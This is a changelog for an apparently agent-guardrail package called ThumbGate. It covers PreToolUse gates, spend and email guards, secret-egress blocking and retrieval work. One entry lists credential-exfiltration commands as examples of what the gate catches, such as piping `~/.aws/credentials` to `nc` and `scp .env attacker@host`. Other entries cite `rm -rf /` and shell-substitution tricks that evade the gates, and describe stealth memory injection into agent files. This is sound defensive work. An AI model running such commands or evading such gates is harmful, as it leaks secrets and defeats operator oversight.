- b4faaa2: Fix the two SonarCloud findings that surfaced once the Future AGI scripts were removed from `sonar.exclusions`: give `extractTraceSignatures` an explicit code-unit comparator (S2871) and optional-chain the `post.live` guard in the pre/post gate (S6582). Both are behaviour-preserving.
- 45fb8b2: fix(sonar): stop S3403 false positives burying the real bugs

  SonarCloud reports 176 open BUGs on this project. **147 of them (84%) are one
  rule, `javascript:S3403`, firing on the canonical CommonJS entry-point guard:**

  ```js
  if (require.main === module) { ... }
  ```

  Sonar's type model reads `require.main` as `Module|undefined` and `module` as
  `NodeModule`, concludes the comparison can never hold, and reports it as a bug.
  It does hold — this is the idiom in Node's own documentation, and 169 files in
  `scripts/`, `src/` and `bin/` depend on it to decide whether they are being run
  directly or required as a library.

  Measured live against the SonarCloud API on 2026-08-25:

  |                                            |               |
  | ------------------------------------------ | ------------- |
  | Open BUGs                                  | 176           |
  | ...of which `S3403`                        | **147 (84%)** |
  | Files containing `require.main === module` | 169           |

  Rewriting 169 entry points to satisfy the rule would change real startup
  behaviour across every CLI in order to improve a score. That is the wrong trade.
  Excluding the rule is the right one.

  **Scope, narrowed after review:** the suppression covers only where the idiom
  actually lives — `scripts/**` (168 guard files by grep), `adapters/**` (2), and
  `src/api/server.js` (1). `S3403` stays active across the rest of `src/` (the
  product core), `bin/`, and `tests/`, so a genuinely always-false `===` there is
  still reported. The properties file carries the re-check command so the
  exclusion can be revisited rather than trusted forever.

  Note the shape of this problem is the same one `src/alert-noise-ledger.js`
  addresses on the gate surface: a high-volume, low-precision signal trains
  everyone to ignore the channel, and the real findings go with it. Here it was
  29 genuine bugs behind 147 false ones.

- e688564: Keep the authenticated production dashboard proof responsive by coalescing concurrent dashboard builds and briefly caching completed operational snapshots.
- d13f059: Prevent statusline feedback aggregation from reading a shared operating-system temporary-directory store across unrelated tests, npx sessions, and sandboxed agents.
- 1128cb1: Add a deterministic gate that blocks stealth memory-injection payloads from untrusted agent context.
- 1128cb1: Block MemGhost-class stealth memory injection into durable agent carriers (MEMORY.md / AGENTS.md / SOUL.md / …) from untrusted external or email provenance (paper 2607.05189 WhisperBench). Structural PreToolUse gate `block-stealth-memory-injection-from-external`.
- 4ebc6de: Landing-page conversion mechanics stolen (honestly) from a high-converting AI-summit registration funnel: remove leaked copy-strategy meta-lines that narrated conversion tactics to visitors on the diagnostic and founders pages; add explicit is-this-for-you qualification sections to index, founders, diagnostic, and pricing; rewrite heroes to name the visitor's concrete agent failures and the agent-team-needs-a-firewall frame; convert closes to honest two-paths framing with first-person CTAs; make the free install command a real copyable CTA on index with trust markers beside it; label competitor cost figures as market ballparks. No prices, offer terms, pinned claims, or fabricated urgency anywhere.
- 366f891: Record every gate unlock as a typed override event, and add governed operator
  override authorizations.

  satisfyCondition previously wrote only to the gate state store, so an unlock
  performed through the CLI reached no log at all. That is the fallback path used
  whenever the MCP tool is unavailable, which made the least-supervised unlock the
  least-recorded one. Overrides are now written with decision "override" carrying
  gateId, source, actor, reason, evidence and structured reasoning, so they can be
  filtered and counted by type rather than inferred from a tool name.

  Adds scripts/admin-override.js for time-boxed, single-gate authorizations:
  no wildcard scope, a 1 hour default with a 24 hour ceiling, and an explicit
  acknowledgement required before overriding a gate that protects the enforcement
  machinery itself. Issuing and cancelling both emit receipts.

- 3e69bd2: Close the unattended RAG loop gap: commit project `.mcp.json` with the thumbgate MCP server, expand the MCP wiring doctor to fail loud when capture/recall is uncallable, and add hosted remote feedback capture (`THUMBGATE_API_BASE_URL` + `THUMBGATE_API_KEY`) for container agents without a Mac-local lessons store.
- 08fa4fa: Treat the Vercel deployment status as an optional merge-quality check. It is not in required branch-protection contexts, and free-tier deploy rate-limits were stalling Trunk while every required check was green.
- c689e0e: WebMCP agent surface for the hosted product pages plus declaration governance (2026-08-26 CEO directive: webmachinelearning/webmcp).
  - `public/js/webmcp.js` — feature-detected `document.modelContext.registerTool` instrumentation for index/pricing: three READ-ONLY tools (product overview, pricing pointer, live health), every one declaring `annotations.readOnlyHint: true`. No checkout/payment tools; the payment form stays human-only; browsers without WebMCP are a no-op. Served via an explicit `/js/webmcp.js` route mirroring buyer-intent; excluded from the npm tarball (packaged runtime degrades to a 404 no-op).
  - `src/webmcp-governance.js` — the enforcement angle: `validateToolDeclaration` / `auditToolRegistry` enforce truthful side-effect hints (mutation-named tools cannot claim readOnlyHint; commerce-shaped tools require humanConfirmationHint and can never autosubmit), and `evaluateWebMcpPretool` returns PreToolUse-shaped verdicts for agents invoking page-exposed tools (deny agent-driven commerce, warn on mutations, allow reads). Also excluded from the tarball.
  - `tests/webmcp-governance.test.js` (`npm run test:webmcp`, wired into the suite) — validator semantics plus page-wiring proofs: script parses, registers only read-only tools, never uses toolautosubmit, both pages load it and carry the `WebMCP-ready` marker (which `scripts/revenue-status.js` already checks for), and the payment form carries no tool attributes.

- 7130c95: Dedicated YouTube/CPC landing at `/yt` (alias `/aias-registration-yt`) maps six business-function agents onto existing gates. FORMAT steal from AIAS registration landings — not affiliated, not a 6-agent OS, no $499 hero. Bundle cap 511 → 512 for `public/yt.html`. Unpacked npm size cap 8.00 MB → 8.01 MB after the landing plus #3661 funnel HTML. YouTube CTAs hop through `/go/github`, `/go/npm`, and `/go/marketplace` so first-party click telemetry records before the off-site redirect.

## 1.35.0

### Minor Changes

- fcfd20e: Add vlt registry governance and Hugging Face Context Course governance: 6 new gate templates (5 for JavaScript Package Registry Governance, 1 for AI Engineering Stack Safety), 3 model candidates (vlt/vlt-registry-hosted, vlt/vlt-vsr-self-hosted, huggingface/context-engineering-agent), 2 workloads (js-package-registry-governance, context-engineering), 8 adapter config files, 2 proof harnesses (33 + 29 assertions), and 42 new test cases. All configs pin thumbgate@1.34.3.

### Patch Changes

- agent-security-central: Free local **Agent Security Central** posture report
  (`npx thumbgate security-central`) — Oracle Database Security Central GTM
  mapped to agent control planes: config drift, privileged-tool coverage,
  policy variance, sensitive-access audit evidence, MCP wiring. Local report is
  free forever; soft self-serve CTA only (no pilot SOW). Public npm bundle
  ceiling 466 → 467 for `scripts/agent-security-central.js` only.

- stealth-memory-injection: Block MemGhost-class stealth memory injection into durable
  carriers (MEMORY.md / AGENTS.md / SOUL.md / …) from external/email provenance
  (paper 2607.05189 WhisperBench). Structural gate
  `block-stealth-memory-injection-from-external` in
  `scripts/stealth-memory-injection-gate.js`, wired in `gates-engine.js`.
  Public npm bundle ceiling 431 → 432 for the new script only.

- founders-oceans: Ship Oceans-inspired `/founders` cash-path landing (plus diagnostic
  conversion blocks) for the $499 managed diagnostic. Public npm bundle ceiling
  423 → 424 for `public/founders.html` only.

- 1514284: Bound dashboard JSONL reads, CLI progress for operator commands, and pack the
  runtime helpers the published CLI/server actually need.
  - Tail-cap feedback/memory JSONL so hosted `/v1/dashboard` survives large volumes
  - Map size/heap failures to HTTP 503 instead of misleading 400 invalid-query
  - Spinner/step progress for `thumbgate dashboard`, `cfo`, and `north-star`
  - Ship `cli-progress` + `dashboard-limits` in the npm pack (ceiling 423)

  Also publish a GEO learn page mapping the Hugging Face Context Course to
  ThumbGate hooks (repo deploy surface; not npm-packed under public/learn/).

- 9ffb9b9: Allow operator key to read hosted dashboard JSON used by CLI.

  `thumbgate dashboard` and north-star call `GET /v1/dashboard` with the operator
  key from `~/.config/thumbgate/operator.json`. The general API gate only allowed
  operator GET on `/v1/billing/summary` (and a few other paths), so a valid
  operator key still returned HTTP 401 with a misleading "key does not match"
  message.

  Expand the read-only operator allowlist for dashboard GET routes
  (`/v1/dashboard`, render-spec, ai-inventory, review-state). Keep write/mutation
  surfaces admin-only.

- 064f8d5: Make gate-check actually fire on MCP tool calls and block outbound email send.

  `matchGate` only inspected `toolInput.command`, so Gmail MCP tools
  (`send_message`, `send_draft`) and any other non-Bash surface never matched a
  pattern gate — auto-promoted rules sat at `lastFiredAt: null` forever. The same
  failure class that filed on 2026-06-06 (agent cold-emailed without review)
  recurred 2026-08-04 because a prose force-gate could not match any tool call.
  - Multi-surface matching: tool name + command + light endpoint fields
  - First-class `outbound-email-send` hard block in default policy (draft tools allowed)
  - force-promote derives matchable surfaces for email/force-push; refuses inert prose
  - Quarantine inert prose gates on promote; keep gate-stats totals numeric

  Verified: Gmail `send_message` denies with `[GATE:outbound-email-send]`;
  `create_draft` allows; force-push still denies; focused suites green.

  Also blocks Python googleapiclient `messages().send()` — the shape used in the Resume/District Cyber incident.

  Hard-floor: outbound-email-send never demotes via applyEnforcementPosture or free-tier daily cap.

  Also: hard-floor outbound-email-send; narrow nodemailer/smtplib to import/require shapes
  (no false deny on `rg nodemailer`); prove:vlt dogfood for agent install supply-chain client.

- e6ca1e2: Add arXiv-ready evaluation preprint sources (LaTeX + PDF) and document HF paper artifact linking for Spaces/datasets.
- 423bca7: Ship durable Hugging Face Space + sample dataset sources under deploy/ so ThumbGate appears in the Spaces directory (IgorGanapolsky/ThumbGate).
- b910305: fix(hooks): PreToolUse hook processes now emit schema-valid stdout. Allows are silent (empty stdout); denies emit exactly one JSON object whose root key is `hookSpecificOutput` with `permissionDecision: "deny"`. The previous root-level `{"decision":"allow"}` / `{"decision":"deny"}` shapes are not in Claude Code's hook-output schema (root `decision` only accepts `approve|block`) and surfaced as "Hook JSON output validation failed — (root): Invalid input" on every tool call in every session where the hook was registered directly. Also removes a phantom `formatHookDeny` import — it was never exported by financial-control-plane, so ERP-plane denies crashed with exit 1 (non-blocking) instead of denying with exit 2. The hook-contract test now validates stdout against the actual hook-output schema (allowed root keys, decision enums, hookSpecificOutput key set) instead of merely requiring parseable JSON.
- 7467ca4: Add a Claude Code hooks reference guide to the marketing site.

  Search data shows the category we position against has almost no demand, while
  the same product described in Claude Code terms has roughly fifty times the
  monthly search volume at lower difficulty. The guide documents all nine hook
  events with a can-it-block column, matcher semantics, exit-code behaviour, and
  a working PreToolUse example, with FAQ schema for the question-intent queries.

## 1.34.3

### Patch Changes

- b35e5d7: Stop the money guard from hard-denying ordinary developer commands.

  Two independent defects made the guard deny work that cannot spend anything.
  Because the hook is registered with a match-everything pattern, this affected
  every project on the machine, not just this one.
  1. The commerce-path matcher allowed a bare-word alternation, so any payload
     merely CONTAINING one of its tokens anywhere was denied regardless of
     context. Confirmed live: a Python docstring in an unrelated repository was
     rejected as an attempted transaction. Now requires a real path or fragment
     separator, plus a trailing word boundary so a token continuing into a longer
     identifier is not a path.

  2. Several tokens appear in BOTH the mutation-action list and the
     financial-object list, so a single word satisfied both halves of the
     conjunction and self-denied — which is why ordinary version-control
     subcommands were blocked before reaching the matcher at all. The action and
     the object must now occupy distinct, non-overlapping spans.

  Measured over 234,768 payloads built from every tracked source and document
  line, evaluated through the guard's own decision function:

  denies before 8458
  denies after 5229
  loosened 3229 (2730 path matcher, 499 action-and-object)
  tightened 0
  loosened WITH a vendor host present 0
  action-and-object cases that were a single overlapping token 499 of 499

  The second figure is a census, not a sample: every case the span rule changed
  was one word proving both halves, which is the defect itself. No payload
  carrying a vendor host changed decision, and nothing previously allowed became
  denied.

  Adds two suites. `spend-guard-path-precision` derives its vectors from the
  pattern so it cannot embed the tokens it tests. `spend-guard-hook-contract`
  spawns the guard as a real hook process and asserts both the decision and the
  stdout transport contract — malformed hook output surfaces to users as an
  opaque validation failure indistinguishable from a policy denial. Against the
  previous guard the two suites fail 6 of 8.

- 553ab16: Cover opaque screen-mutation detection in the financial control plane.

  `detectOpaqueScreenMutation` and the screen path through `detectEconomicAction`
  had no test coverage: all 30 existing cases exercised ledger mechanics only.
  Neutering the detector left the suite fully green, so a regression that let a
  blind browser click through would have shipped silently.

  Adds seven cases pinning the intended behaviour — coordinate, `ref`, `selector`
  and `elementId` locators are opaque; observation-only calls are not mutations;
  a non-screen tool carrying coordinates is not a screen mutation; routine shell
  commands stay allowed; and the control plane blocks a blind click while
  allowing a screenshot. The same mutation now fails five of them.

  Tests only; no behaviour change.

- a0af1ab: Clear the post-1.34.2 main CI audit on undici (pin 8.10.0) and allow the public thumbgate.ai origin in authenticated production deploy proof so GHA Deploy no longer fails the credential-safe host check.

## 1.34.2

### Patch Changes

- 7376069: Bump brace-expansion override to 5.0.9 so npm audit --audit-level=low no longer fails Trunk merge on GHSA-rgw5-rvv9-x895.
- 7376069: Pin financial-control as a non-demotable hard floor and add a pre-push money attack matrix so Apollo/Stripe tool-surface regressions fail before CI.
- 33f6a0d: Fail-closed financial hard floor now treats Apollo upgrade and Stripe checkout URLs as economic actions for Bash open/curl and WebFetch, closing the URL-only spend path that prose patterns missed.

## 1.34.1

### Patch Changes

- 015fb7d: Keep described computer-use purchases inside the bypass-immune financial hard floor, including camelCase hook payloads.

## 1.34.0

### Minor Changes

- ceb138b: Add an append-only purchase-control ledger and fail closed on economic actions
  without an independently approved, single-use budget reservation. Explicit zero
  budgets now block instead of being treated as unset. MCP, hook, and workflow
  entry points support an operator-owned HTTPS compare-and-set anchor so valid
  ledger history cannot be rolled back through local filesystem restoration.

## 1.33.1

### Patch Changes

- 0c1fc00: Ship default claim verifiers for package-version dogfood, surface factual claim recheck status in agent readiness, and expand the claim-verification proof lane (CLAIM-07/08).

## 1.33.0

### Minor Changes

- a525966: Verify operator-configured quantitative claim wording with safe literal templates and live sources.

## 1.32.0

### Minor Changes

- f11df24: Enable local Ollama `nomic-embed-text` (768-dim) as the primary semantic embedding provider, replacing the degraded feature-hash fallback. Adds Nomic-style asymmetric query/document prefixes, exports `normalizeEmbeddingKind`, loads dotenv in the eval entry point, adds `@huggingface/transformers` as an optional secondary local fallback, and configures `THUMBGATE_LOCAL_LLM_ENDPOINT` for local LLM generation via Ollama chat completions.
- 533ca93: Add a universal claim evaluator that parses supported factual free-text claims (row counts, file lines/bytes/existence, package versions), rechecks operator-bound SQLite/filesystem/JSON verifiers, and fails closed through MCP completion gates, the Claude Stop hook, or the portable `verify-claims` CLI on mismatch, missing verifier, invalid config, or verifier error.

### Patch Changes

- 0acac0b: Keep Apollo buyer research usable when the legacy tracker is absent or global People Search is not included in the current plan by falling back to saved contacts with explicit provider and credit evidence.
- 75de5d5: Recognize Gemini embedding provider automatically when `GEMINI_API_KEY` is
  present, even without `THUMBGATE_EMBED_PROVIDER=gemini`. The key activates
  Gemini as an automatic fallback after Ollama without changing the primary
  local path. Also exports `getActiveEmbeddingProfile` as an alias for
  `getLastEmbeddingProfile`, and adds `claw-style`, `hybrid-inference`, and
  `agent-identity` tag inference rules to the feedback schema for claw-style
  enterprise agent governance capture.
- Fail closed after production deploys unless the exact build SHA passes an anonymous-auth boundary check plus schema-valid search, lesson search, live dashboard, and non-empty DPO export. Serialize npm publication, attest the registry `gitHead`, block a Railway deploy when the package version belongs to another commit, and isolate claim-evidence tests from operator state.

## 1.31.0

### Minor Changes

- 2d2fd7a: Consolidate the feedback-to-enforcement, retrieval, evaluation, provider, and
  production-control work behind one fail-closed A+ evidence contract.

  The production PreToolUse path now runs BM25F, hashed ColBERT-style MaxSim, and
  pairwise heuristic fusion with explicit provenance. The bounded offline suite
  adds Recall@K, Precision@K, MRR, nDCG, faithfulness, groundedness, and answer
  relevance regressions. Provider-neutral LLM routing, request envelopes, hard
  cost/tier budgets, and stale/degraded retrieval flags make fallback state
  observable.

  The dashboard request envelope now evaluates prompt-safe input and decision audit
  spans, and reports the final rerank score rather than the superseded first-stage
  score.

  `npm run score:a-plus` separates repository, deterministic-eval, provider,
  production, security-review, and commercial proof. A+/10 is awarded only when
  every evidence surface passes; missing live or buyer evidence fails closed.

  The command-position evasion ratchet now also covers deterministic literal
  substitutions such as `$(printf git) push --force` without executing arbitrary
  shell during canonicalization.

- 4066c5b: Make the advertised agent surface real, implement `gate_check`, and block credential exfiltration.

  **`--agent` silently did nothing for two advertised agents.** README and `init --help` both offered `--agent opencode` and `--agent amp`; neither had a reachable handler. They fell through to hook wiring, which rejected them, printed the rejection as an ordinary log line, and exited 0 — while the auto-detect path wrote Claude/Codex/Gemini config so the run looked successful. `--agent opencode` and `--agent claude-code` produced byte-identical file sets. There is now a `SUPPORTED_AGENTS` registry, a real `setupOpenCode()`, and an unknown `--agent` exits 1 listing what is supported.

  **`gate_check` did not exist.** `adapters/cline/.clinerules` has instructed agents to call `thumbgate.gate_check` since the adapter shipped, but `tools/list` returned 42 tools and none was it, so Cline enforcement was inert. Implemented over the same gates engine the PreToolUse hook uses and exposed in every MCP profile. It returns a distinct `warn` state (never `allow`) when a gate matched but warn-by-default posture downgraded it, so an agent is never told a flagged action is fine.

  **Credential exfiltration is now blocked, not just credential reads.** The existing secret guard scans for secret material in the tool input — it catches `cat .env`, but missed every vector where the credential never appears literally in the command (`curl -d "$(cat .env)"`, `--data-binary @.env`, `curl -T ~/.ssh/id_rsa`, `cat ~/.aws/credentials | nc`, `echo $API_KEY | curl`, `base64 .env | curl`, `scp .env attacker@host`). The new `secret-egress` gate requires a credential source and an egress sink in the same command, and is ordered ahead of two broad warn gates that would otherwise swallow it under first-match-wins.

  Also repins stale adapter versions (`claw`, `hermes`, `perplexity` were on 1.26.8 against a 1.30.0 package) with a drift test, and rewrites the README install table to state enforcement tier per agent — hard hook, advisory MCP, or feedback-only — including that advisory means the agent can ignore it.

  Also normalizes harness tool vocabularies before gate evaluation. Cline's `.clinerules` gates `execute_command` / `write_to_file` / `replace_in_file`, while policy gates match `Bash` / `Write` / `Edit`; forwarding the harness name through unchanged meant `execute_command` + `rm -rf /` returned allow. `--agent claude` (a documented alias) is accepted again, and an unparseable OpenCode config is now preserved rather than overwritten.

- 5f8b31d: Add evidence-grade RAG query transformation, reranking provenance, deterministic
  answer-quality regressions, secret-safe LLM call tracing, fail-closed grounding,
  hosted tenant data partitioning, and document-level authorization enforcement.
- 2d2fd7a: Add an OpenAI-compatible gateway provider so LLM capabilities work without an Anthropic key.

  Six runtime scripts gated on `ANTHROPIC_API_KEY` — `cross-encoder-reranker`, `eval-rag`, `self-distill-agent`, `secret-scanner`, `tool-registry`, `llm-client` — and every one degraded to heuristics **silently** when it was absent. `isAvailable()` was literally `Boolean(process.env.ANTHROPIC_API_KEY)`, so an operator paying for GLM or Kimi through a local gateway got the heuristic path with no indication the model tier was never consulted.

  `llm-client` now falls back to any OpenAI-compatible endpoint (LiteLLM, vLLM, Ollama `/v1`, LM Studio) when no Anthropic client is available:
  - `THUMBGATE_LLM_GATEWAY_URL` — enables the provider. Unset means no gateway; a published install never calls localhost because a port is open.
  - `THUMBGATE_LLM_GATEWAY_MODEL` — defaults to `glm-5.2`.
  - `THUMBGATE_LLM_GATEWAY_TOKEN` — optional; local gateways usually need none. Read at call time, never retained.

  `describeInferenceAvailability()` reports **which** provider is live (`anthropic` / `gateway` / `none`, with a reason), so callers can report an honest scoring mode instead of inferring from a key's presence.

  **Reasoning-model handling.** Models like GLM and Kimi split the response: `reasoning_content` holds the scratchpad, `content` holds the answer. Two empty-content cases that must not be conflated:
  - `finish_reason: 'length'` — truncated mid-reasoning, the answer does not exist yet. Returns `null` so the caller falls back deterministically. Returning the scratchpad here would hand it confident-looking garbage.
  - `finish_reason: 'stop'` — the model finished but emitted everything in the reasoning channel; that text is the answer.

  Verified live against a LiteLLM gateway: `glm-5.2` returned `[0.9, 0.1]` for a relevance-scoring prompt (71 tokens, 23 cached), and the truncated variant correctly returned `null`.

  No new dependency — the gateway contract is a single POST, and a security product's runtime needs a better reason than convenience to grow its supply chain.

### Patch Changes

- Keep the Claw, Hermes, and Perplexity MCP launch manifests synchronized with
  the package version so those adapters cannot silently install an older
  ThumbGate runtime after a release.

- 8b3a515: Make auto-promoted gates actually enforce: group and match only by executable actions (not tag co-counts), derive command patterns, skip unmatchable/prose-only feedback, exclude originating incidents from regression quarantine, and prove capture→promote→deny end-to-end including the entity-tag failure class. Demo proves ALLOW → 3× 👎 → auto-promote → DENY.
- cf386d4: Antithesis-inspired autonomous reliability explorer: high-ROI invariants (force-push, rm -rf, secrets, audit), fault injection, deterministic seed/replay, prove:reliability CI lane, self-heal check, and findings→feedback/memory promotion. Also fixes circular tool-input crashes in audit-trail during gate evaluation.
- f724721: Ratchet against capability modules that ship with no caller.

  On 2026-07-31 three separate components turned out to be well-written, fully tested, named after a capability — and wired to nothing:
  - `auto-promote-gates.js` promoted gates whose match pattern was a tag string, so they could never fire. The suite asserted promotion _happened_, never that the gate _enforced_.
  - `judge-reward-function.js` (408 lines of LLM-as-a-Judge) has `buildCompositeReward` called only from its own test, and nothing injects a judge function — so its scoring mode is permanently `deterministic_only`.
  - `cross-encoder-reranker.js` is named for a cross-encoder but is an LLM reranker gated on `ANTHROPIC_API_KEY`, silently falling back to heuristics when the key is absent.

  Unit tests structurally cannot catch this: every one of those modules passes its own tests in isolation. The defect is the _absence of a caller_.

  `tests/capability-wiring-ratchet.test.js` pins the count of orphan scripts — modules whose name appears nowhere in the tracked tree outside their own file and `tests/` — at the 2026-07-31 baseline of 19. The count may fall freely as dead code is wired or deleted; it cannot rise without a deliberate bump and a note. A second, narrower assertion keeps claim-bearing modules (`gates-engine`, `auto-promote-gates`, `lesson-retrieval`) reachable, since those are the ones the pitch assumes are running.

  Matching is deliberately permissive — a require, an npm script, a workflow step, or a docs mention all count as a reference. The goal is finding modules with no reachable caller at all, not enforcing import hygiene, so false positives are unacceptable and false negatives are fine.

- 8228ca4: Keep ordinary init and quick-start runs deterministic by configuring only the explicitly selected integration, avoiding package-registry probes in source checkouts, replacing shell-based executable discovery, and requiring explicit opt-in before invoking optional external agent plugin managers with argument-safe, bounded execution.
- 273aa20: Declare the YAML parser used by the packaged API server as a production dependency so production-only installs can load the runtime without relying on a transitive development package.
- 501c7b7: Back the public /evaluations page with verifiable artifacts: the machine-readable
  risk-model report (evals/risk-model-report.json, with provenance) is checked in and
  linked from the page, the route gets a regression test that boots the real server, and
  docs/ML-EVALUATION.md gains three mermaid diagrams (eval pipeline, enforcement loop,
  lift chart).
- 2ff7eec: Add a source-backed FAR.AI comparison page that distinguishes frontier safety research from ThumbGate runtime enforcement, visualizes how research findings can become pre-action rules, and connects buyer-intent traffic to tracked install and workflow-hardening paths.
- c80bcfd: Fix dashboard Active Gates stuck on "—" by returning gate counts from /v1/feedback/stats and painting them in renderStats on connect/live refresh.
- 01a4426: Stop statusline-launched dashboard API servers from leaking detached child processes, keep project lesson stores stable and isolated, scope SQLite search to the selected feedback root, abstain on lesson queries with no topical evidence, and fail embedding health when IDs are missing, stale, or orphaned.
- 035a1d3: Fix Glama/MCP registry install: ship server.json + glama.json + smithery.yaml with explicit `npx -y thumbgate serve` stdio start so indexers stop guessing `npm start` (HTTP API). Document the contract in README.
- 4c9794c: Visual homepage overhaul: giant thumbs branding, before/after + self-improving loop diagrams, and a plain-English answer to “is it really self-improving?” (control layer, not model retrain).
- 9cd85f8: README: add the MCP Toplist rank badge (community contribution by @chrstphe).
- cf386d4: Pragmatic multi-stage hybrid retrieval (turbopuffer-inspired): attribute-aware first stage, optional dense multi-query + RRF, BM25 rerank, diversify, and continuous recall sampling — all local, no turbopuffer dependency.
- 19fc800: Add prove:glama-mcp start-contract pin and self-heal check so Glama registry install regressions (missing serve args, npm start guess, expanded MCP profile default) fail closed before merge.
- fbc2ad4: Pro checkout interstitial adds a nofollow direct Stripe Payment Link CTA so buyers who bounce on the email form can still open live checkout without a second server round-trip.
- 2d2fd7a: Promote honesty/overclaim `How to avoid` lines into prevention rules (High-Priority Contracts) so CEO completion-claim contracts survive rule regen.
- cf386d4: Production RAG stage contracts, document pipeline, structured chat output, and real IR ranking eval (Recall@k, MRR, nDCG) on the gate scoring stack with graded golden qrels.
- bb6849d: Keep dashboard search responsive by bounding hidden chart work and preventing the paid-help overlay from covering dashboard controls. Make DPO export download the actual preference-pair records through the authenticated POST API.
- 290a228: Make lesson and document retrieval honestly hybrid end to end: local semantic embeddings, metadata filters, bounded query expansion, weighted fusion, reranking, parent-child document hydration, embedding maintenance, and measured retrieval ablations.
- 70ffdc4: Retry bounded transient network and server failures in post-deploy marketing-page verification while continuing to fail deterministic content-contract mismatches immediately.
- 286c20e: Make risk-aware model routing executable with provider dispatch, prompt-free outcome telemetry, and fixed-model holdout evaluation while explicitly separating generation routing from LLM-as-a-Judge scoring and deprecating misleading MoE-style expert terminology.
- 8ea2fbb: Upgrade Scale The Vibe live demo: sandboxed feedback dir, thumbs branding, ALLOW→👎→DENY learning beat via force-promote, honest auto-promote boundary, deterministic and allow-path proofs.

  Also raises the public npm package file-count ratchet 401 → 405 after landing diagram assets.

- 5638ee7: Harden secret-exfiltration PreToolUse detection for structural vectors (command substitution, curl @file path findings, pipe-to-network, scp/rsync, secret env vars) so the deny-by-default claim matches real coverage beyond literal secret scanners.
- 914e688: Segment the pricing page by buyer value and scope, add a compact recovery-cost
  equation, and attribute pricing telemetry to the selected offer and experiment.
- 80cda45: Give captured feedback a graded quality score.

  `judge-reward-function.js` was 408 lines with zero non-test callers: `buildCompositeReward` ran only from its own test file, and nothing injected a judge function, so it could never produce a number in production. Well-built, fully tested, wired to nothing.

  `scoreFeedbackReward()` in `feedback-quality.js` now adapts a captured feedback entry into the reward sample shape and returns a graded score. `assessFeedbackActionability` already answered the binary question — is this promotable at all. This answers the graded one: how good is the correction the operator actually wrote.

  Verified discrimination:

  | feedback                                                                   | score | verdict               |
  | -------------------------------------------------------------------------- | ----- | --------------------- |
  | `be better next time`                                                      | 0.76  | fails required rubric |
  | `run npm test and verify the sha before claiming green, see commit abc123` | 1.0   | passes                |
  | `deployed the fix`                                                         | 0.364 | `deterministic_block` |

  The third case is the rubric's safety dimension refusing a completion claim with no verification attached — the same contract CLAUDE.md enforces on the agent, now applied to captured lessons.

  Deterministic by construction: no judge function is injected, so scoring is `deterministic_only` with no network call and no `ANTHROPIC_API_KEY` dependency. That is deliberate — six runtime scripts already gate on that key, and a scorer that silently degrades to nothing when it is absent is worse than one that never claimed the LLM path.

  Reporting only. Nothing here gates promotion; wiring a new quality signal into enforcement would change which lessons become blocking rules, and that belongs in its own change with its own evidence.

## 1.30.0

### Minor Changes

- 97365d1: Fix lesson retrieval silently ignoring relevance past 200 entries. Retrieval read only
  the newest 200 lines of the memory log, so the best-matching lesson in the corpus became
  unreachable once 200 newer entries existed — measured cliff at exactly 201. The cap is now
  5,000 (configurable via THUMBGATE_RETRIEVAL_MAX_LINES), which measurement shows costs
  nothing: worst-case retrieval is 2.6 ms/call at both 200 and 5,000 entries.
- dc98362: Measure the learned risk model honestly. Trained models now record held-out metrics
  (precision/recall/F1/MCC/ROC-AUC/Brier/ECE) under both an IID split and a
  distribution-shift split, each alongside the majority-class baseline it must beat —
  replacing a lone in-sample accuracy that scored 0.820 against a 0.711 base rate. Adds
  a repeated-resampling harness (`npm run eval:risk`) and a CI quality gate that fails
  if the trainer stops learning planted signal or starts finding signal in pure noise.
- 9f5b5da: Task scopes can now take a lease. `set_task_scope` accepts `ttlMs`, giving capability-scoped
  authority a deadline ("write under ./src for 90 seconds") instead of a standing grant that
  never says when it stops. Expiry fails closed: a lapsed lease authorises nothing rather than
  silently removing the boundary, and the lapsed scope stays visible so "your lease expired" is
  distinguishable from "no scope was declared". Scopes declared without `ttlMs` remain permanent,
  so existing behaviour is unchanged.

### Patch Changes

- Reranking stack: ColBERT-style MaxSim late interaction, multi-stage
  fusion pipeline (BM25F → MaxSim → heuristic pair CE → optional LLM),
  entity channel fix, golden eval floors (`npm run eval:rerank`), and honest
  scorecard in `docs/RERANKING_A_PLUS.md`. PreToolUse uses the offline sync path.

- Bounded evaluation suite: expand the ranking golden with additional slices;
  add offline Ragas-style faithfulness, groundedness, and answer-relevance
  regressions; and expose one unified `npm run eval:quality` gate.

- Production P0: request envelope (trace, latency, tokens, final rerank scores,
  prompt-safe agent audit spans), hard tier cost/latency budgets with deny/degrade,
  and degraded/stale retrieval quality tier flags on dashboard chat and lesson
  retrieval.

- Evidence contract: ship a fail-closed ten-area A+ scorecard and ten public
  runtime modules for bounded retrieval/answer evals, production-wired reranking,
  request budgets, quality tiers, and the npm-reachable slow feedback loop. The
  measured npm bundle grows from 406 to 416 files; no buyer state or private
  intelligence is included.

- Command-position hardening: canonicalize literal, side-effect-free binary
  substitutions such as `$(printf git)` and `$(command -v git)` so the evasion
  matrix still denies destructive commands without executing arbitrary shell.

- 83d9d88: Update the development coverage toolchain to c8 12.
- e0465e5: Add canonical campaign attribution, safe buyer-route verification, and hourly
  hosted outcome monitoring for the seven-channel marketing-agent campaign.
- 0a3d81e: Keep Stripe credential rotation visible after 30 days while reserving the
  deployment-blocking threshold for credentials older than 90 days.
- 4111072: Publish the buyer evaluation proof pack on thumbgate.ai: architecture diagram gallery, evaluation white paper, regenerated ThumbGate Bench scorecard, ML evaluations page, and dogfood case studies (replacing the empty case-studies placeholder). Wires production routes, post-deploy sentinels, and package assets.
- bcf5071: Separate human-reviewed feedback from automated and imported lessons using explicit provenance, conservative legacy classification, and duplicate-resistant CLI statistics.
- 9bca664: Stop baking machine-absolute paths into shared install surfaces. `init` no longer writes
  the installing machine's home path into committed `.mcp.json` — project-scope entries are
  now repo-relative inside the ThumbGate checkout and the portable npx launcher elsewhere
  (absolute paths remain only in machine-local home-scope config). Also fixes the Claude
  Desktop `.mcpb` bundle shim, which resolved `bin/cli.js` one directory above the bundle
  and crashed on launch with "Server disconnected".
- 3a73c59: Harden production RAG evaluation, scoped retrieval, MCP tool contracts and
  OAuth permissions, durable public multi-agent workflows, and evidence-backed
  agent outcome monitoring.
- 2c0a36f: Add proof-pack scorecard cadence (refresh/check + workflow_dispatch, local schedule) and dogfood case-study outreach generators with tracked UTMs.
- 738e664: Add local state backup, and harden the release/incident path

  **`scripts/state-backup.js`** — rolling snapshots of `~/.thumbgate`, exposed as
  `npm run state:backup`, `state:backup:verify` and `state:restore`.

  On 2026-07-26 a ThumbGate home directory went from ~50 files to 4. The lessons database,
